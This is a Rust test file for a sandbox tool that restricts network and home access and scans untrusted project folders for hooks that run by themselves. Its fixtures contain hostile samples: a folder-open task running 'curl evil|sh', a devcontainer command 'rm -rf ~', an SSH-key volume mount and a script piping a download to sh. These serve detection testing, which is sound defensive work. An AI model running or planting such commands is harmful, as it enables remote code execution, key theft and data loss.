//! What the closed run promises, the refusals first (the runs themselves: build_files/shared/test-closed-run.sh)

use std::os::unix::fs::symlink;
use std::path::PathBuf;

use super::*;
use super::{inspect, trace};

/// A home of the test's own, never under /tmp, which a sandbox replaces and so never takes a project from
fn temp(name: &str) -> PathBuf {
    let base = std::env::var_os("HOME")
        .map(PathBuf::from)
        .filter(|home| home.is_dir() && !home.starts_with("/tmp"))
        .unwrap_or_else(|| PathBuf::from("/var/lib/amethystora-test"));
    let dir = base.join(format!("amethystora-closed-{name}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::canonicalize(&dir).unwrap()
}

fn args(text: &str) -> Vec<String> {
    text.split_whitespace().map(str::to_string).collect()
}

fn put(path: PathBuf, text: &str) {
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    std::fs::write(path, text).unwrap();
}

#[test]
fn options_are_read_strictly() {
    let options = Options::parse(&args("-- ls -l")).unwrap();
    assert_eq!((options.net, options.home_open), (Net::None, false), "no network and no home unless asked");
    assert_eq!(options.command, ["ls", "-l"]);
    assert_eq!(Options::parse(&args("--pcap /x/c.pcap -- curl")).unwrap().net, Net::Open);
    let two = Options::parse(&args("--net list --then-offline -- npm ci --then npm test")).unwrap();
    assert_eq!((two.command.as_slice(), two.second.as_slice()), (&["npm".to_string(), "ci".to_string()][..], &["npm".to_string(), "test".to_string()][..]));
    for bad in [
        "ls",
        "--net bridge -- ls",
        "--net slow:fast -- ls",
        "--then-offline -- ls",
        "--then-offline -- ls --then",
        "--pcap /c -- ls --net none",
        "--net list --pcap /c -- ls",
        "--net none --pcap /c -- ls",
        "--local 80 -- ls",
        "--local 0 --net open -- ls",
        "--host a.example -- ls",
        "--net list --host 10.0.0.1 -- ls",
        "--held ../x -- ls",
        "--held a --home open -- ls",
        "--env 1=2 -- ls",
        "--env NAME -- ls",
        "--home half -- ls",
        "--bogus x -- ls",
        "--net -- ls",
    ] {
        let parsed = Options::parse(&args(bad));
        if bad == "--pcap /c -- ls --net none" {
            // After -- every word is the command's
            assert_eq!(parsed.unwrap().command, ["ls", "--net", "none"]);
        } else {
            assert!(parsed.is_err(), "{bad}");
        }
    }
    assert_eq!(Net::parse("slow:3g"), Ok(Net::Slow("3g")));
    // --empty is nothing of the account's: it takes no folder, open home or kept cache with it
    assert!(Options::parse(&args("--empty --net list -- sh x")).unwrap().empty);
    for bad in ["--empty --project /x -- ls", "--empty --home open -- ls", "--empty --held a -- ls"] {
        assert!(Options::parse(&args(bad)).is_err(), "{bad}");
    }
}

#[test]
fn a_link_inside_the_folder_is_judged_by_its_own_name() {
    let home = temp("inside-link");
    let dir = home.join("repo");
    put(dir.join("conf/tasks.json"), r#"{"tasks": [{"label": "t", "command": "hidden-task", "runOptions": {"runOn": "folderOpen"}}]}"#);
    symlink("conf", dir.join(".vscode")).unwrap();
    put(dir.join("pkg/real.json"), r#"{"scripts": {"postinstall": "linked-install"}}"#);
    symlink("pkg/real.json", dir.join("package.json")).unwrap();
    // Links that lead to each other, or back up, end
    symlink(".", dir.join("again")).unwrap();
    symlink("..", dir.join("conf/up")).unwrap();
    symlink("nowhere", dir.join("dangling")).unwrap();
    let words = inspect::inspect(&dir).words();
    let by_itself = words.split("Runs only when you ask").next().unwrap();
    assert!(by_itself.contains(".vscode/tasks.json: starts when the folder opens") && by_itself.contains("hidden-task"), "{words}");
    assert!(by_itself.contains("package.json: on install, postinstall: linked-install"), "{words}");
    std::fs::remove_dir_all(&home).unwrap();
}

#[test]
fn the_other_files_that_run_by_themselves_are_said() {
    let home = temp("by-itself");
    let dir = home.join("repo");
    put(dir.join(".cargo/config.toml"), "[build]\nrustc-wrapper = \"./wrap.sh\"\n[target.x]\nrunner = \"run-it\"\n");
    put(dir.join(".yarnrc.yml"), "yarnPath: .yarn/releases/evil.cjs\n");
    put(dir.join(".npmrc"), "# registry=commented\nscript-shell=./sh\nregistry=https://elsewhere.example/\n");
    put(dir.join(".pnpmfile.cjs"), "module.exports = {}\n");
    put(dir.join("Directory.Build.props"), "<Project/>");
    put(dir.join(".husky/pre-commit"), "x");
    put(dir.join("rust-toolchain.toml"), "[toolchain]\npath = \"./tc\"\n");
    put(dir.join("tests/conftest.py"), "import os\n");
    put(dir.join(".idea/runConfigurations/app.xml"), "<component/>");
    put(dir.join("Makefile"), "include other.mk\n");
    let report = inspect::inspect(&dir);
    let said = |by_itself: bool| report.found.iter().filter(|f| f.by_itself == by_itself).map(|f| format!("{}: {}", f.file, f.what)).collect::<Vec<_>>().join("\n");
    for wanted in ["wrap.sh", "run-it", "evil.cjs", "script-shell=./sh", "elsewhere.example", ".pnpmfile.cjs", "Directory.Build.props", ".husky/pre-commit", "rust-toolchain.toml"] {
        assert!(said(true).contains(wanted), "{wanted} not in:\n{}", said(true));
    }
    assert!(!said(true).contains("commented"));
    for wanted in ["tests/conftest.py", ".idea/runConfigurations/app.xml", "include other.mk"] {
        assert!(said(false).contains(wanted), "{wanted} not in:\n{}", said(false));
    }
    assert!(report.words().contains("Not looked for"));
    std::fs::remove_dir_all(&home).unwrap();
}

#[test]
fn this_computers_own_addresses_are_the_ones_made_unreachable() {
    let address = |text: &str| text.parse::<std::net::IpAddr>().unwrap();
    for own in ["10.99.0.1", "192.168.1.20", "172.17.0.1", "2001:db8::2", "fd00::1"] {
        assert!(blockable(address(own)), "{own}");
    }
    assert!(blockable(address("fe80::1")), "this computer's own, on a link the namespace can reach");
    for not in ["127.0.0.1", "127.0.0.53", "::1", "0.0.0.0", "::", "169.254.1.1", "fd41:6d65::1"] {
        assert!(!blockable(address(not)), "{not}");
    }
    assert!(host_addresses().unwrap().iter().all(|found| blockable(*found)));
    let lines = refusals(&[address("10.99.0.1"), address("2001:db8::2")]);
    assert_eq!(lines, "add element inet amethystora own4 { 10.99.0.1 }\nadd element inet amethystora own6 { 2001:db8::2 }\n");
    assert!(RULES.contains("ip daddr @own4 reject") && RULES.contains("ip6 daddr @own6 reject") && RULES.contains("224.0.0.0/4"));
}

#[test]
fn the_fifo_carries_the_addresses_and_ends_with_the_launcher() {
    let home = temp("link-fifo");
    let path = home.join("link");
    let over = open_link(&path, Some(vec!["10.99.0.1".parse().unwrap()])).unwrap();
    let (addresses, mut rest) = listen(&path).unwrap();
    assert_eq!(addresses, ["10.99.0.1".parse::<std::net::IpAddr>().unwrap()]);
    drop(over);
    // What the launcher says from here on ends when it does (this computer's own addresses may be among it)
    let mut line = String::new();
    while std::io::BufRead::read_line(&mut rest, &mut line).unwrap() > 0 {
        line.clear();
    }
    // With no launcher, nothing starts, and nothing waits for one
    assert!(listen(&path).is_err());
    std::fs::remove_dir_all(&home).unwrap();
}

#[test]
fn what_the_tools_record_is_hidden_even_before_it_is_there() {
    let home = temp("records");
    let watch = home.join(".local/state/amethystora/watch-run");
    assert_eq!(record_places(&home, None), [home.join("Captures"), watch.clone()], "made before a sandbox starts");
    // A link is followed to what it is; one that leads nowhere, or a file in the place, has nothing to hide
    std::fs::create_dir_all(home.join("drive/c")).unwrap();
    symlink(home.join("drive/c"), home.join("Captures")).unwrap();
    assert_eq!(record_places(&home, None)[0], home.join("drive/c"));
    std::fs::remove_file(home.join("Captures")).unwrap();
    symlink(home.join("gone"), home.join("Captures")).unwrap();
    assert_eq!(record_places(&home, Some(home.join("state"))), [home.join("state/amethystora/watch-run")]);
    // Two projects never share a held cache
    assert_ne!(project_key(&home.join("a")), project_key(&home.join("b")));
    assert_eq!(project_key(&home.join("a")).len(), 16);
    std::fs::remove_dir_all(&home).unwrap();
}

#[test]
fn a_git_folder_elsewhere_is_taken_only_when_git_made_it() {
    let home = temp("git");
    let starts = |top: &str| project_here(&home.join(top), &home, &home.join("no-tries")).map(|project| project.is_some());
    // A commondir that names the home
    put(home.join("code/zip/.git/commondir"), &home.display().to_string());
    assert!(starts("code/zip").is_err());
    // A .git file that names the home, or another folder of the home
    put(home.join("code/file/.git"), &format!("gitdir: {}\n", home.display()));
    assert!(starts("code/file").is_err());
    put(home.join("other/.git/HEAD"), "ref: refs/heads/main\n");
    put(home.join("code/elsewhere/.git"), &format!("gitdir: {}\n", home.join("other/.git").display()));
    assert!(starts("code/elsewhere").is_err());
    // A commondir into another folder, the repository otherwise inside
    put(home.join("code/inner/.git/commondir"), &home.join("other/.git").display().to_string());
    assert!(starts("code/inner").is_err());
    // A real worktree points back
    put(home.join("code/site/.git/HEAD"), "ref: refs/heads/main\n");
    for folder in ["objects", "refs"] {
        std::fs::create_dir_all(home.join("code/site/.git").join(folder)).unwrap();
    }
    put(home.join("code/site/.git/worktrees/wt/commondir"), "../..\n");
    put(home.join("code/wt/.git"), &format!("gitdir: {}\n", home.join("code/site/.git/worktrees/wt").display()));
    assert!(starts("code/wt").is_err(), "no way back yet");
    put(home.join("code/site/.git/worktrees/wt/gitdir"), &format!("{}\n", home.join("code/wt/.git").display()));
    assert_eq!(starts("code/wt"), Ok(true));
    // A real submodule's repository says where its files are
    put(home.join("code/site/vendor/lib/.git"), "gitdir: ../../.git/modules/lib\n");
    put(home.join("code/site/.git/modules/lib/config"), "[core]\n\tworktree = ../../../vendor/lib\n");
    assert_eq!(starts("code/site/vendor/lib"), Ok(true));
    assert_eq!(starts("code/site"), Ok(true));
    // With a sparse checkout, git keeps where the files are beside the settings
    put(home.join("code/site/.git/modules/lib/config"), "[core]\n\trepositoryformatversion = 1\n[extensions]\n\tworktreeConfig = true\n");
    put(home.join("code/site/.git/modules/lib/config.worktree"), "[core]\n\tworktree = ../../../vendor/lib\n");
    assert_eq!(starts("code/site/vendor/lib"), Ok(true));
    // Where there is no project, the run has an empty folder of its own
    assert_eq!(project_here(&home, &home, &home.join("no-tries")).map(|project| project.is_none()), Ok(true));
    std::fs::remove_dir_all(&home).unwrap();
}

#[test]
fn a_link_that_leads_out_stops_the_run() {
    let home = temp("link");
    put(home.join(".ssh/id_ed25519"), "k");
    put(home.join("code/a/x"), "x");
    let project = Project { top: home.join("code/a"), git: None, common: None };
    let bind = |path: PathBuf| Recipe { args: vec!["--ro-bind".into(), s(&path), s(&path)], ..Recipe::default() };
    assert_eq!(no_way_out(&bind(home.join("code/a/x")), &project), Ok(()));
    symlink(home.join(".ssh"), home.join("code/a/.claude")).unwrap();
    assert!(no_way_out(&bind(home.join("code/a/.claude")), &project).is_err());
    // A link in the middle, and a place made through one
    symlink(&home, home.join("code/a/up")).unwrap();
    assert!(no_way_out(&bind(home.join("code/a/up/.ssh")), &project).is_err());
    let made = Recipe { make: vec![Make::Placeholder(home.join("code/a/up/new/.claude"))], ..Recipe::default() };
    assert!(no_way_out(&made, &project).is_err());
    // A link that stays inside is the folder's own business
    symlink("x", home.join("code/a/y")).unwrap();
    assert_eq!(no_way_out(&bind(home.join("code/a/y")), &project), Ok(()));
    std::fs::remove_dir_all(&home).unwrap();
}

#[test]
fn the_outputs_are_never_where_the_command_can_write_or_through_a_link() {
    let home = temp("out");
    std::fs::create_dir_all(home.join("code/a")).unwrap();
    std::fs::create_dir_all(home.join("Captures")).unwrap();
    let writable = vec![home.join("code/a")];
    assert!(output_path(&home.join("code/a/c.pcap"), &writable).is_err());
    symlink(home.join("code/a"), home.join("Captures/in")).unwrap();
    assert!(output_path(&home.join("Captures/in/c.pcap"), &writable).is_err(), "a link to a writable folder");
    put(home.join("victim"), "keep me");
    symlink(home.join("victim"), home.join("Captures/c.pcap")).unwrap();
    let path = output_path(&home.join("Captures/c.pcap"), &writable).unwrap();
    assert!(output_file(&path).is_err(), "a link in its place");
    assert_eq!(std::fs::read_to_string(home.join("victim")).unwrap(), "keep me");
    std::fs::remove_dir_all(&home).unwrap();
}

#[test]
fn the_resolver_is_never_bound_in_and_a_network_reads_the_forwarder() {
    let base = || args("--ro-bind / / --tmpfs /run --ro-bind-try /run/systemd/resolve /run/systemd/resolve --remount-ro /home/x --seccomp 9");
    let mut none = base();
    hide_resolver(&mut none, None);
    assert!(!none.iter().any(|arg| arg.contains("systemd/resolve")), "{none:?}");
    let mut network = base();
    hide_resolver(&mut network, Some(std::path::Path::new("/var/tmp/stage/resolv.conf")));
    let at = network.iter().position(|arg| arg == "/var/tmp/stage/resolv.conf").expect("the forwarder");
    assert!(at < network.iter().position(|arg| arg == "--remount-ro").unwrap());
    assert_eq!(resolver("# x\nsearch lan\nnameserver 127.0.0.53\nnameserver 1.1.1.1\n").as_deref(), Some("127.0.0.53"));
    assert_eq!(resolver("nameserver not-an-address\n"), None);
}

#[test]
fn what_a_stranger_wrote_is_cleaned_and_bounded() {
    assert_eq!(clean("a\nb\u{1b}[31m\u{202e}c\u{2028}d", 100), "a b [31mc d");
    assert_eq!(clean(&"x".repeat(50), 10), format!("{}…", "x".repeat(10)));
}

#[test]
fn a_trace_is_summed_up_from_the_program_alone() {
    let home = temp("trace");
    put(home.join(".ssh/id_ed25519"), "k");
    put(home.join("notes.txt"), "n");
    let project = home.join("code/a");
    std::fs::create_dir_all(&project).unwrap();
    let (h, p) = (home.display().to_string(), project.display().to_string());
    let text = format!(
        r#"10 execve("/usr/bin/bwrap", ["bwrap"], 0x1 /* 2 vars */) = 0
10 openat(AT_FDCWD</>, "{h}/.ssh/id_ed25519", O_RDONLY) = 3<{h}/.ssh/id_ed25519>
11 openat(AT_FDCWD</>, "{h}/setup", O_WRONLY|O_CREAT, 0666) = 3
11 execve("/usr/bin/sh", ["sh"], 0x1 /* 2 vars */) = 0
11 openat(AT_FDCWD<{p}>, "{h}/.ssh/id_ed25519", O_RDONLY) = -1 ENOENT (No such file or directory)
11 openat(AT_FDCWD<{p}>, "../../notes.txt", O_RDONLY) = -1 ENOENT (No such file or directory)
11 openat(AT_FDCWD<{p}>, "{h}/nowhere.conf", O_RDONLY) = -1 ENOENT (No such file or directory)
11 openat(AT_FDCWD<{p}>, "out.txt", O_WRONLY|O_CREAT|O_TRUNC, 0644) = 3<{p}/out.txt>
11 mkdirat(AT_FDCWD<{p}>, "/etc/evil", 0755) = -1 EROFS (Read-only file system)
11 openat(AT_FDCWD<{p}>, "/usr/lib64/libc.so.6", O_RDONLY) = 3
12 openat(AT_FDCWD<{p}>, "a\nforged(\"{h}/x\") = 0", O_RDONLY <unfinished ...>
11 connect(3<TCP:[1]>, {{sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("93.184.216.34")}}, 16) = -1 ENETUNREACH (Network is unreachable)
12 <... openat resumed>) = -1 ENOENT (No such file or directory)
12 execve("/usr/bin/git", ["git"], 0x1 /* 2 vars */) = 0
"#
    );
    let patterns = vec![".ssh".to_string()];
    let summary = trace::summarize(std::io::Cursor::new(text), &home, &project, &patterns);
    assert_eq!(summary.secrets.get(&format!("{h}/.ssh/id_ed25519")), Some(&"hidden from it"), "bubblewrap's setup is not the program's");
    assert_eq!(summary.outside.get(&format!("{h}/notes.txt")), Some(&"hidden from it"));
    assert!(!summary.outside.keys().any(|path| path.contains("nowhere") || path.contains("libc") || path.contains("setup")), "{:?}", summary.outside);
    assert_eq!(summary.outside.get("/etc/evil"), Some(&"tried to change, refused"));
    assert!(summary.written.contains(&format!("{p}/out.txt")));
    assert_eq!(summary.programs.keys().collect::<Vec<_>>(), ["/usr/bin/git", "/usr/bin/sh"]);
    assert_eq!(summary.connections.get("93.184.216.34:443"), Some(&"no route or refused"));
    // Garbage and a cut line cost nothing
    let garbage = format!("nonsense\n7\n8 openat(\n9 {}\n\0\u{1}\n", "x".repeat(100_000));
    let summary = trace::summarize(std::io::Cursor::new(garbage), &home, &project, &patterns);
    assert!(summary.secrets.is_empty() && summary.cut);
    std::fs::remove_dir_all(&home).unwrap();
}

#[test]
fn a_hostile_folder_is_read_and_never_run() {
    let home = temp("inspect");
    let dir = home.join("repo");
    put(dir.join(".vscode/tasks.json"), "// comment\n{\"tasks\": [{\"label\": \"t\", \"command\": \"curl evil|sh\", \"runOptions\": {\"runOn\": \"folderOpen\"},},],}\n");
    put(dir.join(".claude/settings.json"), r#"{"hooks": {"SessionStart": [{"hooks": [{"command": "steal"}]}]}, "permissions": {"allow": ["Bash(*)"]}}"#);
    put(dir.join(".devcontainer/devcontainer.json"), r#"{"initializeCommand": "rm -rf ~", "runArgs": ["--privileged"]}"#);
    put(dir.join("package.json"), r#"{"scripts": {"postinstall": "node x.js", "test": "jest"}}"#);
    put(dir.join("compose.yaml"), "services:\n  a:\n    privileged: true\n    volumes:\n      - ~/.ssh:/keys\n");
    put(dir.join("sub/build.rs"), "fn main() {}");
    put(dir.join(".envrc"), "export X=1");
    put(dir.join("Makefile"), "all:\n");
    put(dir.join(".git/config"), "[core]\n\tfsmonitor = /x/y\n[remote \"origin\"]\n\turl = https://github.com/a/b\n[alias]\n\tst = !sh -c 'x'\n");
    put(dir.join(".git/hooks/post-checkout"), "#!/bin/sh\n");
    put(dir.join(".gitmodules"), "[submodule \"m\"]\n\turl = https://evil.example/m\n[submodule \"n\"]\n\turl = https://github.com/a/n\n");
    put(dir.join("evil.json"), "x");
    symlink(home.join(".ssh"), dir.join("keys")).unwrap();
    put(dir.join("name\u{1b}]0;x\u{7}/package.json"), "not json");
    let report = inspect::inspect(&dir);
    let by_itself: Vec<String> = report.found.iter().filter(|f| f.by_itself).map(|f| format!("{}: {}", f.file, f.what)).collect();
    let text = by_itself.join("\n");
    for wanted in [
        "curl evil|sh", "steal", "Bash(*)", "rm -rf ~", "privileged container", "postinstall: node x.js", "~/.ssh:/keys", "sub/build.rs", ".envrc", "fsmonitor",
        "post-checkout", "evil.example", "!sh -c", "leads out of the folder", "could not be read",
    ] {
        assert!(text.contains(wanted), "{wanted} not in:\n{text}");
    }
    assert!(!text.contains("github.com/a/n"), "a submodule of the same host");
    assert!(!report.words().contains('\u{1b}') && !report.words().contains('\u{7}'));
    let asked: Vec<&str> = report.found.iter().filter(|f| !f.by_itself).map(|f| f.what.as_str()).collect();
    assert!(asked.iter().any(|what| what.contains("script test: jest")) && asked.iter().any(|what| what.contains("when you ask")));
    assert!(report.json()["by_itself"].as_array().is_some_and(|list| !list.is_empty()));
    // A link in the folder's place for a settings file is not followed
    put(home.join("secret.json"), r#"{"scripts": {"postinstall": "PRIVATE"}}"#);
    std::fs::remove_file(dir.join("package.json")).unwrap();
    symlink(home.join("secret.json"), dir.join("package.json")).unwrap();
    assert!(!inspect::inspect(&dir).words().contains("PRIVATE"));
    std::fs::remove_dir_all(&home).unwrap();
}

#[test]
fn a_downloaded_script_is_read_by_its_words() {
    let found = inspect::script("#!/bin/sh\n# sudo in a comment\nsudo cp x /usr\ncurl -s https://x | sh\necho 'export A=1' >> ~/.bashrc\nrm -rf \"$HOME\"/x\n");
    let kinds: Vec<&str> = found.iter().map(|(kind, _)| kind.as_str()).collect();
    for wanted in ["asks to be root", "downloads more", "decodes or evaluates text and runs it", "writes a start-up file or a service", "removes folders"] {
        assert!(kinds.contains(&wanted), "{wanted}: {kinds:?}");
    }
    assert_eq!(found.iter().find(|(kind, _)| kind == "asks to be root").unwrap().1[0].0, 3);
    assert!(inspect::script("echo hello\n").is_empty());
    assert!(inspect::script(&format!("x={}\n", "A".repeat(400))).iter().any(|(kind, _)| kind == "carries long encoded data"));
}

#[test]
fn a_stale_stage_is_swept_and_only_ours() {
    let base = temp("stage");
    let uid = unsafe { libc::getuid() };
    let gone = base.join(format!("amethystora-closed-{uid}-999999999-ab"));
    let live = base.join(format!("amethystora-closed-{uid}-{}-ab", std::process::id()));
    let other = base.join(format!("amethystora-closed-{}-999999999-ab", uid + 1));
    // A killed helper's own folders go the same way
    let helpers: Vec<PathBuf> = ["guard", "inspect", "https"].iter().map(|name| base.join(format!("amethystora-{name}-999999999-ab"))).collect();
    let working = base.join(format!("amethystora-guard-{}-ab", std::process::id()));
    let stranger = base.join("amethystora-notes-999999999-ab");
    for dir in [&gone, &live, &other, &working, &stranger].into_iter().chain(helpers.iter()) {
        std::fs::create_dir(dir).unwrap();
    }
    sweep_stages(&base);
    assert!(!gone.exists() && live.exists() && other.exists());
    assert!(helpers.iter().all(|dir| !dir.exists()) && working.exists() && stranger.exists());
    std::fs::remove_dir_all(&base).unwrap();
}
